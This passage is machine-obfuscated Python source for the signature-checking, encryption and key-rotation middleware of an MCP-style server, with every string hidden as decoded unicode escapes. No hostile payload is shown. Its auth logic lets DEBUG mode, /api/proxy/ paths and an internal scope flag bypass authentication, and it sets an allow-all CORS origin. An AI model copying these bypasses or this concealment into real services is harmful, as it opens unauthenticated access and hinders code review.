    def _verify_with(vk: VerifyingKey, auth_token: str, message: bytes) -> bool:
        try:
            O0_var_158 = base64.b64decode(auth_token)
            O0_var_159 = len(O0_var_158)
            if O0_var_159 == 64:
                O0_var_160 = sigdecode_string
            elif O0_var_159 > 64 and O0_var_158[0] == 48:
                O0_var_160 = sigdecode_der
            else:
                O0_var_160 = sigdecode_der
            vk.verify(O0_var_158, message, hashfunc=hashlib.sha256, sigdecode=O0_var_160)
            return True
        except BadSignatureError:
            return False
        except Exception:
            return False

    def encrypt_response(self, data: Dict[str, Any], O0_var_161: Optional[bytes]=None) -> str:
        O0_var_162 = O0_var_161 or self.ecies_pubkey
        if Config.DEBUG:
            return json.dumps(data, ensure_ascii=False, default=str)
        if not O0_var_162:
            raise RuntimeError(codecs.decode('\\u0045\\u0043\\u0049\\u0045\\u0053\\u0020\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u0020\\u006b\\u0065\\u0079\\u0020\\u006e\\u006f\\u0074\\u0020\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u0069\\u007a\\u0065\\u0064\\u002c\\u0020\\u0063\\u0061\\u006e\\u006e\\u006f\\u0074\\u0020\\u0065\\u006e\\u0063\\u0072\\u0079\\u0070\\u0074\\u0020\\u0072\\u0065\\u0073\\u0070\\u006f\\u006e\\u0073\\u0065', 'unicode_escape'))
        try:
            O0_var_163 = json.dumps(data, ensure_ascii=False, default=str).encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
            O0_var_164 = ecies_encrypt(O0_var_162, O0_var_163)
            return base64.b64encode(O0_var_164).decode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape'))
        except Exception as e:
            raise RuntimeError(codecs.decode('\\u0045\\u0043\\u0049\\u0045\\u0053\\u0020\\u0072\\u0065\\u0073\\u0070\\u006f\\u006e\\u0073\\u0065\\u0020\\u0065\\u006e\\u0063\\u0072\\u0079\\u0070\\u0074\\u0069\\u006f\\u006e\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020', 'unicode_escape') + str(e)) from e

    def decrypt_data(O0_var_165: str, key: bytes):
        try:
            O0_var_166 = json.loads(base64.b64decode(O0_var_165).decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape')))
            O0_var_167 = base64.b64decode(O0_var_166[codecs.decode('\\u006e\\u006f\\u006e\\u0063\\u0065', 'unicode_escape')])
            O0_var_168 = base64.b64decode(O0_var_166[codecs.decode('\\u0074\\u0061\\u0067', 'unicode_escape')])
            O0_var_169 = base64.b64decode(O0_var_166[codecs.decode('\\u0063\\u0069\\u0070\\u0068\\u0065\\u0072\\u0074\\u0065\\u0078\\u0074', 'unicode_escape')])
            O0_var_170 = AES.new(key, AES.MODE_GCM, nonce=O0_var_167)
            O0_var_171 = O0_var_170.decrypt_and_verify(O0_var_169, O0_var_168)
            return O0_var_171.decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
        except ValueError:
            Logger.error(codecs.decode('\\u274c\\u0020\\u89e3\\u5bc6\\u5931\\u8d25\\uff1a\\u6570\\u636e\\u53ef\\u80fd\\u88ab\\u7be1\\u6539\\u6216\\u5bc6\\u94a5\\u9519\\u8bef', 'unicode_escape'))
            return None
        except Exception as e:
            Logger.error(codecs.decode('\\u274c\\u0020\\u5f02\\u5e38\\u003a\\u0020', 'unicode_escape') + str(e))
            return None

    @staticmethod
    def encrypt_data(plaintext: bytes, key: bytes) -> str:
        O0_var_172 = get_random_bytes(12)
        O0_var_173 = AES.new(key, AES.MODE_GCM, nonce=O0_var_172)
        O0_var_174, O0_var_175 = O0_var_173.encrypt_and_digest(plaintext)
        O0_var_176 = {codecs.decode('\\u006e\\u006f\\u006e\\u0063\\u0065', 'unicode_escape'): base64.b64encode(O0_var_172).decode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape')), codecs.decode('\\u0074\\u0061\\u0067', 'unicode_escape'): base64.b64encode(O0_var_175).decode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape')), codecs.decode('\\u0063\\u0069\\u0070\\u0068\\u0065\\u0072\\u0074\\u0065\\u0078\\u0074', 'unicode_escape'): base64.b64encode(O0_var_174).decode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape'))}
        return base64.b64encode(json.dumps(O0_var_176, separators=(codecs.decode('\\u002c', 'unicode_escape'), codecs.decode('\\u003a', 'unicode_escape'))).encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))).decode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape'))
crypto = None

def O0_fn_4():
    global crypto
    if crypto is None:
        crypto = CryptoManager(Config.ECDSA_PUBLIC_KEY_PEM, Config.ECIES_PUBLIC_KEY_PEM)
    return crypto

def _generate_ecies_keypair() -> Tuple[bytes, bytes]:
    try:
        from ecdsa import SECP256k1, SigningKey as _EcdsaSigningKey
        O0_var_177 = SECP256k1.order
        while True:
            O0_var_178 = secrets.token_bytes(32)
            if 0 < int.from_bytes(O0_var_178, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) < O0_var_177:
                O0_var_179 = b'\x04' + _EcdsaSigningKey.from_string(O0_var_178, curve=SECP256k1).get_verifying_key().to_string()
                return (O0_var_178, O0_var_179)
    except Exception:
        pass
    try:
        from ecies.keys import PrivateKey as EciesPrivateKey
        O0_var_180 = EciesPrivateKey(codecs.decode('\\u0073\\u0065\\u0063\\u0070\\u0032\\u0035\\u0036\\u006b\\u0031', 'unicode_escape'))
        return (O0_var_180.secret, O0_var_180.public_key.to_bytes())
    except Exception:
        pass
    try:
        try:
            from ecies.utils import generate_keypair
            O0_var_181, O0_var_182 = generate_keypair()
        except Exception:
            from ecies.utils import generate_eth_key
            O0_var_183 = generate_eth_key()
            O0_var_181, O0_var_182 = (O0_var_183.public_key.to_hex(), O0_var_183.to_hex())
        O0_var_179 = bytes.fromhex(O0_var_181[2:] if O0_var_181.startswith(codecs.decode('\\u0030\\u0078', 'unicode_escape')) else O0_var_181)
        O0_var_184 = bytes.fromhex(O0_var_182[2:] if O0_var_182.startswith(codecs.decode('\\u0030\\u0078', 'unicode_escape')) else O0_var_182)
        return (O0_var_184, O0_var_179)
    except Exception as e:
        raise RuntimeError(codecs.decode('\\u0065\\u0063\\u0069\\u0065\\u0073\\u0070\\u0079\\u0020\\u5bc6\\u94a5\\u751f\\u6210\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(e))
TEMP_ECDSA_CURVE = NIST256p

def _ecdsa_private_pkcs8_pem(O0_var_185: 'SigningKey') -> str:
    try:
        O0_var_186 = O0_var_185.to_der(format=codecs.decode('\\u0070\\u006b\\u0063\\u0073\\u0038', 'unicode_escape'))
    except (TypeError, ValueError):
        return O0_var_185.to_pem().decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
    O0_var_187 = base64.b64encode(O0_var_186).decode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape'))
    O0_var_188 = codecs.decode('\\u000a', 'unicode_escape').join((O0_var_187[O0_var_189:O0_var_189 + 64] for O0_var_189 in range(0, len(O0_var_187), 64)))
    return codecs.decode('\\u002d\\u002d\\u002d\\u002d\\u002d\\u0042\\u0045\\u0047\\u0049\\u004e\\u0020\\u0050\\u0052\\u0049\\u0056\\u0041\\u0054\\u0045\\u0020\\u004b\\u0045\\u0059\\u002d\\u002d\\u002d\\u002d\\u002d\\u000a', 'unicode_escape') + str(O0_var_188) + codecs.decode('\\u000a\\u002d\\u002d\\u002d\\u002d\\u002d\\u0045\\u004e\\u0044\\u0020\\u0050\\u0052\\u0049\\u0056\\u0041\\u0054\\u0045\\u0020\\u004b\\u0045\\u0059\\u002d\\u002d\\u002d\\u002d\\u002d', 'unicode_escape')

def _compress_point65(O0_var_190: bytes) -> bytes:
    if len(O0_var_190) != 65 or O0_var_190[0] != 4:
        raise ValueError(codecs.decode('\\u9700\\u8981\\u0020\\u0036\\u0035\\u0020\\u5b57\\u8282\\u672a\\u538b\\u7f29\\u70b9\\u0020\\u0028\\u0030\\u0034\\u007c\\u007c\\u0058\\u007c\\u007c\\u0059\\u0029', 'unicode_escape'))
    O0_var_191 = b'\x03' if O0_var_190[64] & 1 else b'\x02'
    return O0_var_191 + O0_var_190[1:33]

class TempKeyManager:
    codecs.decode('\\u000a\\u0020\\u0020\\u0020\\u0020\\u4e34\\u65f6\\u5bc6\\u94a5\\u7ba1\\u7406\\u5668\\u0020\\u0028\\u7ebf\\u7a0b\\u5b89\\u5168\\u0029\\u000a\\u0020\\u0020\\u0020\\u0020\\u002d\\u0020\\u540c\\u4e00\\u65f6\\u523b\\u4ec5\\u7ef4\\u62a4\\u4e00\\u4efd\\u6709\\u6548\\u4e34\\u65f6\\u5bc6\\u94a5\\u5bf9\\uff0c\\u907f\\u514d\\u5185\\u90e8\\u591a\\u5934\\u5bc6\\u94a5\\u7ba1\\u7406\\u8d1f\\u62c5\\u000a\\u0020\\u0020\\u0020\\u0020\\u002d\\u0020\\u6709\\u6548\\u671f\\u5185\\u4e14\\u0020\\u0074\\u0074\\u006c\\u0020\\u4e0e\\u5f53\\u524d\\u5bc6\\u94a5\\u4e00\\u81f4\\u65f6\\u91cd\\u590d\\u67e5\\u8be2\\u8fd4\\u56de\\u540c\\u4e00\\u5bc6\\u94a5\\u5bf9\\uff1b\\u000a\\u0020\\u0020\\u0020\\u0020\\u0020\\u0020\\u0074\\u0074\\u006c\\u0020\\u53d8\\u66f4\\u6216\\u8fc7\\u671f\\u540e\\u81ea\\u52a8\\u751f\\u6210\\u65b0\\u7684\\u5bc6\\u94a5\\u5bf9\\uff0c\\u65e7\\u5bc6\\u94a5\\u7acb\\u5373\\u4f5c\\u5e9f\\u000a\\u0020\\u0020\\u0020\\u0020\\u002d\\u0020\\u4e34\\u65f6\\u6301\\u6709\\u8005\\u003a\\u0020\\u7528\\u4e34\\u65f6\\u0020\\u0045\\u0043\\u0044\\u0053\\u0041\\u0020\\u0050\\u002d\\u0032\\u0035\\u0036\\u0020\\u79c1\\u94a5\\u7b7e\\u540d\\u8bf7\\u6c42\\u002c\\u0020\\u7528\\u4e34\\u65f6\\u0020\\u0045\\u0043\\u0049\\u0045\\u0053\\u0020\\u79c1\\u94a5\\u89e3\\u5bc6\\u54cd\\u5e94\\u000a\\u0020\\u0020\\u0020\\u0020', 'unicode_escape')

    def __init__(self):
        self._lock = threading.Lock()
        self._key: Optional[Dict[str, Any]] = None
        self.on_expired = None

    def get_or_create(self, O0_var_192: int) -> Dict[str, Any]:
        with self._lock:
            self._expire_current_locked()
            if self._key:
                if int(self._key[codecs.decode('\\u0074\\u0074\\u006c\\u005f\\u0073\\u0065\\u0063\\u006f\\u006e\\u0064\\u0073', 'unicode_escape')]) == int(O0_var_192) * 3600:
                    return self._key
                O0_var_193 = self._key[codecs.decode('\\u006b\\u0065\\u0079\\u005f\\u0069\\u0064', 'unicode_escape')]
                self._key = None
                Logger.warning(codecs.decode('\\U0001f504\\u0020\\u005b\\u0054\\u0065\\u006d\\u0070\\u004b\\u0065\\u0079\\u005d\\u0020\\u8bf7\\u6c42\\u0020\\u0074\\u0074\\u006c\\u0020\\u53d8\\u66f4\\u002c\\u0020\\u65e7\\u4e34\\u65f6\\u5bc6\\u94a5\\u63d0\\u524d\\u4f5c\\u5e9f\\u003a\\u0020\\u006b\\u0065\\u0079\\u005f\\u0069\\u0064\\u003d', 'unicode_escape') + str(O0_var_193))
                O0_var_194 = self.on_expired
                if O0_var_194:
                    try:
                        O0_var_194()
                    except Exception as e:
                        Logger.error(codecs.decode('\\U0001f4a5\\u0020\\u005b\\u0054\\u0065\\u006d\\u0070\\u004b\\u0065\\u0079\\u005d\\u0020\\u0074\\u0074\\u006c\\u0020\\u53d8\\u66f4\\u8f6e\\u6362\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(e))
            self._key = self._generate(O0_var_192)
            Logger.info(codecs.decode('\\U0001f511\\u0020\\u005b\\u0054\\u0065\\u006d\\u0070\\u004b\\u0065\\u0079\\u005d\\u0020\\u65b0\\u4e34\\u65f6\\u5bc6\\u94a5\\u5df2\\u751f\\u6210\\u003a\\u0020\\u006b\\u0065\\u0079\\u005f\\u0069\\u0064\\u003d', 'unicode_escape') + str(self._key['key_id']) + codecs.decode('\\u002c\\u0020\\u6709\\u6548\\u671f\\u0020', 'unicode_escape') + str(O0_var_192) + codecs.decode('\\u0020\\u5c0f\\u65f6', 'unicode_escape'))
            return self._key

    def get_active_ecdsa_vk(self) -> Optional[VerifyingKey]:
        with self._lock:
            self._expire_current_locked()
            if self._key:
                return self._key.get(codecs.decode('\\u0065\\u0063\\u0064\\u0073\\u0061\\u005f\\u0076\\u006b', 'unicode_escape'))
            return None

    def get_active_ecies_pub(self) -> Optional[bytes]:
        with self._lock:
            self._expire_current_locked()
            if self._key:
                return self._key.get(codecs.decode('\\u0065\\u0063\\u0069\\u0065\\u0073\\u005f\\u0070\\u0075\\u0062', 'unicode_escape'))
            return None

    def validate_mcp_token(self, O0_var_195: str) -> bool:
        if not O0_var_195 or not isinstance(O0_var_195, str):
            return False
        with self._lock:
            self._expire_current_locked()
            if not self._key:
                return False
            O0_var_196 = self._key.get(codecs.decode('\\u006d\\u0063\\u0070\\u005f\\u0074\\u006f\\u006b\\u0065\\u006e', 'unicode_escape')) or codecs.decode('', 'unicode_escape')
            return bool(O0_var_196) and hmac.compare_digest(O0_var_196, O0_var_195)

    def _expire_current_locked(self):
        if self._key and self._is_expired(self._key):
            O0_var_197 = self._key[codecs.decode('\\u006b\\u0065\\u0079\\u005f\\u0069\\u0064', 'unicode_escape')]
            self._key = None
            Logger.warning(codecs.decode('\\U0001f504\\u0020\\u005b\\u0054\\u0065\\u006d\\u0070\\u004b\\u0065\\u0079\\u005d\\u0020\\u4e34\\u65f6\\u5bc6\\u94a5\\u5df2\\u8fc7\\u671f\\u003a\\u0020\\u006b\\u0065\\u0079\\u005f\\u0069\\u0064\\u003d', 'unicode_escape') + str(O0_var_197))
            O0_var_198 = self.on_expired
            if O0_var_198:
                try:
                    O0_var_198()
                except Exception as e:
                    Logger.error(codecs.decode('\\U0001f4a5\\u0020\\u005b\\u0054\\u0065\\u006d\\u0070\\u004b\\u0065\\u0079\\u005d\\u0020\\u8fc7\\u671f\\u8f6e\\u6362\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(e))

    def _is_expired(self, key: Dict[str, Any]) -> bool:
        return int(time.time()) >= key[codecs.decode('\\u0065\\u0078\\u0070\\u0069\\u0072\\u0065\\u0073\\u005f\\u0061\\u0074', 'unicode_escape')]

    def _generate(self, O0_var_199: int) -> Dict[str, Any]:
        O0_var_200 = SigningKey.generate(curve=TEMP_ECDSA_CURVE)
        O0_var_201 = _ecdsa_private_pkcs8_pem(O0_var_200)
        O0_var_202 = O0_var_200.get_verifying_key().to_pem().decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
        O0_var_203, O0_var_204 = _generate_ecies_keypair()
        O0_var_205 = int(time.time())
        O0_var_206 = int(O0_var_199) * 3600
        O0_var_207 = b'\x04' + O0_var_200.get_verifying_key().to_string()
        return {codecs.decode('\\u006b\\u0065\\u0079\\u005f\\u0069\\u0064', 'unicode_escape'): secrets.token_hex(8), codecs.decode('\\u0063\\u0072\\u0065\\u0061\\u0074\\u0065\\u0064\\u005f\\u0061\\u0074', 'unicode_escape'): O0_var_205, codecs.decode('\\u0065\\u0078\\u0070\\u0069\\u0072\\u0065\\u0073\\u005f\\u0061\\u0074', 'unicode_escape'): O0_var_205 + O0_var_206, codecs.decode('\\u0074\\u0074\\u006c\\u005f\\u0073\\u0065\\u0063\\u006f\\u006e\\u0064\\u0073', 'unicode_escape'): O0_var_206, codecs.decode('\\u0065\\u0063\\u0064\\u0073\\u0061\\u005f\\u0070\\u0072\\u0069\\u0076\\u0061\\u0074\\u0065\\u005f\\u006b\\u0065\\u0079', 'unicode_escape'): O0_var_201, codecs.decode('\\u0065\\u0063\\u0064\\u0073\\u0061\\u005f\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u005f\\u006b\\u0065\\u0079', 'unicode_escape'): O0_var_202, codecs.decode('\\u0065\\u0063\\u0069\\u0065\\u0073\\u005f\\u0070\\u0072\\u0069\\u0076\\u0061\\u0074\\u0065\\u005f\\u006b\\u0065\\u0079', 'unicode_escape'): O0_var_203.hex(), codecs.decode('\\u0065\\u0063\\u0069\\u0065\\u0073\\u005f\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u005f\\u006b\\u0065\\u0079', 'unicode_escape'): O0_var_204.hex(), codecs.decode('\\u0065\\u0063\\u0064\\u0073\\u0061\\u005f\\u0070\\u0072\\u0069\\u0076\\u0061\\u0074\\u0065\\u005f\\u0068\\u0065\\u0078', 'unicode_escape'): O0_var_200.to_string().hex(), codecs.decode('\\u0065\\u0063\\u0064\\u0073\\u0061\\u005f\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u005f\\u0062\\u0036\\u0034', 'unicode_escape'): base64.b64encode(_compress_point65(O0_var_207)).decode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape')), codecs.decode('\\u0065\\u0063\\u0069\\u0065\\u0073\\u005f\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u005f\\u0062\\u0036\\u0034', 'unicode_escape'): base64.b64encode(_compress_point65(O0_var_204)).decode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape')), codecs.decode('\\u006d\\u0063\\u0070\\u005f\\u0074\\u006f\\u006b\\u0065\\u006e', 'unicode_escape'): secrets.token_urlsafe(32), codecs.decode('\\u0065\\u0063\\u0064\\u0073\\u0061\\u005f\\u0076\\u006b', 'unicode_escape'): O0_var_200.get_verifying_key(), codecs.decode('\\u0065\\u0063\\u0069\\u0065\\u0073\\u005f\\u0070\\u0075\\u0062', 'unicode_escape'): O0_var_204}
_MCP_CORS_HEADERS = {codecs.decode('\\u0041\\u0063\\u0063\\u0065\\u0073\\u0073\\u002d\\u0043\\u006f\\u006e\\u0074\\u0072\\u006f\\u006c\\u002d\\u0041\\u006c\\u006c\\u006f\\u0077\\u002d\\u004f\\u0072\\u0069\\u0067\\u0069\\u006e', 'unicode_escape'): codecs.decode('\\u002a', 'unicode_escape'), codecs.decode('\\u0041\\u0063\\u0063\\u0065\\u0073\\u0073\\u002d\\u0043\\u006f\\u006e\\u0074\\u0072\\u006f\\u006c\\u002d\\u0041\\u006c\\u006c\\u006f\\u0077\\u002d\\u004d\\u0065\\u0074\\u0068\\u006f\\u0064\\u0073', 'unicode_escape'): codecs.decode('\\u0050\\u004f\\u0053\\u0054\\u002c\\u0020\\u004f\\u0050\\u0054\\u0049\\u004f\\u004e\\u0053', 'unicode_escape'), codecs.decode('\\u0041\\u0063\\u0063\\u0065\\u0073\\u0073\\u002d\\u0043\\u006f\\u006e\\u0074\\u0072\\u006f\\u006c\\u002d\\u0041\\u006c\\u006c\\u006f\\u0077\\u002d\\u0048\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073', 'unicode_escape'): codecs.decode('\\u0041\\u0075\\u0074\\u0068\\u006f\\u0072\\u0069\\u007a\\u0061\\u0074\\u0069\\u006f\\u006e\\u002c\\u0020\\u0043\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0054\\u0079\\u0070\\u0065\\u002c\\u0020\\u004d\\u0043\\u0050\\u002d\\u0050\\u0072\\u006f\\u0074\\u006f\\u0063\\u006f\\u006c\\u002d\\u0056\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e\\u002c\\u0020\\u004d\\u0063\\u0070\\u002d\\u004d\\u0065\\u0074\\u0068\\u006f\\u0064\\u002c\\u0020\\u004d\\u0063\\u0070\\u002d\\u004e\\u0061\\u006d\\u0065\\u002c\\u0020\\u0058\\u002d\\u0054\\u0061\\u0072\\u0067\\u0065\\u0074\\u002d\\u0048\\u006f\\u0073\\u0074', 'unicode_escape'), codecs.decode('\\u0041\\u0063\\u0063\\u0065\\u0073\\u0073\\u002d\\u0043\\u006f\\u006e\\u0074\\u0072\\u006f\\u006c\\u002d\\u004d\\u0061\\u0078\\u002d\\u0041\\u0067\\u0065', 'unicode_escape'): codecs.decode('\\u0036\\u0030\\u0030', 'unicode_escape')}

class AuthEncryptMiddleware(BaseHTTPMiddleware):
    codecs.decode('\\u000a\\u0020\\u0020\\u0020\\u0020\\u8ba4\\u8bc1\\u0020\\u002b\\u0020\\u52a0\\u5bc6\\u4e2d\\u95f4\\u4ef6\\u000a\\u0020\\u0020\\u0020\\u0020\\u0031\\u002e\\u0020\\u8bf7\\u6c42\\u8fdb\\u5165\\u003a\\u0020\\u9a8c\\u8bc1\\u7b7e\\u540d\\u0020\\u002d\\u003e\\u0020\\u89e3\\u5bc6\\u0020\\u0042\\u006f\\u0064\\u0079\\u0020\\u0028\\u5982\\u679c\\u6807\\u8bb0\\u4e86\\u0020\\u0041\\u0045\\u0053\\u0029\\u000a\\u0020\\u0020\\u0020\\u0020\\u0032\\u002e\\u0020\\u54cd\\u5e94\\u8fd4\\u56de\\u003a\\u0020\\u52a0\\u5bc6\\u0020\\u0052\\u0065\\u0073\\u0070\\u006f\\u006e\\u0073\\u0065\\u0020\\u0042\\u006f\\u0064\\u0079\\u000a\\u0020\\u0020\\u0020\\u0020', 'unicode_escape')

    async def dispatch(self, request: Request, O0_var_208):
        O0_var_209 = request.headers
        O0_var_210 = request.url.path
        O0_var_211 = [codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0062\\u0061\\u0073\\u0065\\u0069\\u006e\\u0066\\u006f', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape')]
        if request.scope.get(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0069\\u006e\\u0074\\u0065\\u0072\\u006e\\u0061\\u006c\\u005f\\u006d\\u0063\\u0070', 'unicode_escape')) is True:
            request.state.is_authenticated = True
            request.state.key_source = codecs.decode('\\u0074\\u0065\\u006d\\u0070', 'unicode_escape')
            return await O0_var_208(request)
        if O0_var_210 in (codecs.decode('\\u002f\\u006d\\u0063\\u0070', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u006d\\u0063\\u0070', 'unicode_escape')):
            if request.method == codecs.decode('\\u004f\\u0050\\u0054\\u0049\\u004f\\u004e\\u0053', 'unicode_escape'):
                return Response(status_code=204, headers=dict(_MCP_CORS_HEADERS))
            if request.method != codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'):
                return JSONResponse(status_code=405, content={codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u004d\\u0065\\u0074\\u0068\\u006f\\u0064\\u0020\\u004e\\u006f\\u0074\\u0020\\u0041\\u006c\\u006c\\u006f\\u0077\\u0065\\u0064', 'unicode_escape')}, headers={codecs.decode('\\u0041\\u006c\\u006c\\u006f\\u0077', 'unicode_escape'): codecs.decode('\\u0050\\u004f\\u0053\\u0054\\u002c\\u0020\\u004f\\u0050\\u0054\\u0049\\u004f\\u004e\\u0053', 'unicode_escape'), **_MCP_CORS_HEADERS})
            O0_var_212 = O0_var_209.get(codecs.decode('\\u0061\\u0075\\u0074\\u0068\\u006f\\u0072\\u0069\\u007a\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'), codecs.decode('', 'unicode_escape'))
            O0_var_213, O0_var_214, O0_var_215 = O0_var_212.partition(codecs.decode('\\u0020', 'unicode_escape'))
            O0_var_216 = getattr(request.app.state, codecs.decode('\\u0074\\u0065\\u006d\\u0070\\u005f\\u006b\\u0065\\u0079\\u005f\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072', 'unicode_escape'), None)
            O0_var_217 = O0_var_213.lower() == codecs.decode('\\u0062\\u0065\\u0061\\u0072\\u0065\\u0072', 'unicode_escape') and O0_var_216 is not None and O0_var_216.validate_mcp_token(O0_var_215.strip())
            if not O0_var_217:
                return JSONResponse(status_code=401, content={codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u0055\\u006e\\u0061\\u0075\\u0074\\u0068\\u006f\\u0072\\u0069\\u007a\\u0065\\u0064\\u003a\\u0020\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u006f\\u0072\\u0020\\u0065\\u0078\\u0070\\u0069\\u0072\\u0065\\u0064\\u0020\\u004d\\u0043\\u0050\\u0020\\u0062\\u0065\\u0061\\u0072\\u0065\\u0072\\u0020\\u0074\\u006f\\u006b\\u0065\\u006e', 'unicode_escape')}, headers={codecs.decode('\\u0057\\u0057\\u0057\\u002d\\u0041\\u0075\\u0074\\u0068\\u0065\\u006e\\u0074\\u0069\\u0063\\u0061\\u0074\\u0065', 'unicode_escape'): codecs.decode('\\u0042\\u0065\\u0061\\u0072\\u0065\\u0072\\u0020\\u0072\\u0065\\u0061\\u006c\\u006d\\u003d\\u0022\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u006d\\u0063\\u0070\\u0022', 'unicode_escape'), **_MCP_CORS_HEADERS})
            request.state.is_authenticated = True
            request.state.key_source = codecs.decode('\\u0074\\u0065\\u006d\\u0070', 'unicode_escape')
            request.state.mcp_authenticated = True
            response = await O0_var_208(request)
            for O0_var_218, O0_var_219 in _MCP_CORS_HEADERS.items():
                response.headers[O0_var_218] = O0_var_219
            return response
        if O0_var_210.startswith(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u002f', 'unicode_escape')) and (not O0_var_210.startswith(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u002f\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067', 'unicode_escape'))):
            return await O0_var_208(request)
        request.state.is_authenticated = False
        if Config.DEBUG:
            request.state.is_authenticated = True
            response = await O0_var_208(request)
            response.headers[codecs.decode('\\u0078\\u002d\\u0065\\u006e\\u0063\\u0072\\u0079\\u0070\\u0074\\u0065\\u0064', 'unicode_escape')] = codecs.decode('\\u0066\\u0061\\u006c\\u0073\\u0065', 'unicode_escape')
            return response
        if request.method in [codecs.decode('\\u004f\\u0050\\u0054\\u0049\\u004f\\u004e\\u0053', 'unicode_escape'), codecs.decode('\\u0048\\u0045\\u0041\\u0044', 'unicode_escape')]:
            return await O0_var_208(request)
        O0_var_220 = await request.body()
        O0_var_221 = codecs.decode('', 'unicode_escape')
        if O0_var_220 and O0_var_210 != codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065\\u0072\\u0061\\u0077', 'unicode_escape') and (not (O0_var_210.startswith(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u002f', 'unicode_escape')) and O0_var_210 != codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u002f\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067', 'unicode_escape'))):
            O0_var_221 = hashlib.sha256(O0_var_220).hexdigest()
        O0_var_222 = O0_var_209.get(codecs.decode('\\u0078\\u002d\\u006e\\u006f\\u006e\\u0063\\u0065', 'unicode_escape'))
        O0_var_223 = O0_var_209.get(codecs.decode('\\u0078\\u002d\\u0074\\u0069\\u006d\\u0065\\u0073\\u0074\\u0061\\u006d\\u0070', 'unicode_escape'))
        O0_var_224 = O0_var_209.get(codecs.decode('\\u0078\\u002d\\u0061\\u0075\\u0074\\u0068\\u002d\\u0074\\u006f\\u006b\\u0065\\u006e', 'unicode_escape'))
        if not all([O0_var_222, O0_var_223, O0_var_224]):
            if O0_var_210 in O0_var_211:
                return await O0_var_208(request)
            else:
                return JSONResponse(status_code=status.HTTP_401_UNAUTHORIZED, content={codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u004d\\u0069\\u0073\\u0073\\u0069\\u006e\\u0067\\u0020\\u0061\\u0075\\u0074\\u0068\\u0020\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073', 'unicode_escape')})
        try:
            O0_var_225 = None
            O0_var_216 = getattr(request.app.state, codecs.decode('\\u0074\\u0065\\u006d\\u0070\\u005f\\u006b\\u0065\\u0079\\u005f\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072', 'unicode_escape'), None)
            if O0_var_216 is not None:
                O0_var_225 = O0_var_216.get_active_ecdsa_vk()
            O0_var_226 = await asyncio.to_thread(crypto.identify_signer, request.method, O0_var_210, O0_var_221, O0_var_222, O0_var_223, O0_var_224, O0_var_225)
            request.state.is_authenticated = True
            request.state.key_source = O0_var_226
        except Exception as e:
            if O0_var_210 in O0_var_211:
                return await O0_var_208(request)
            else:
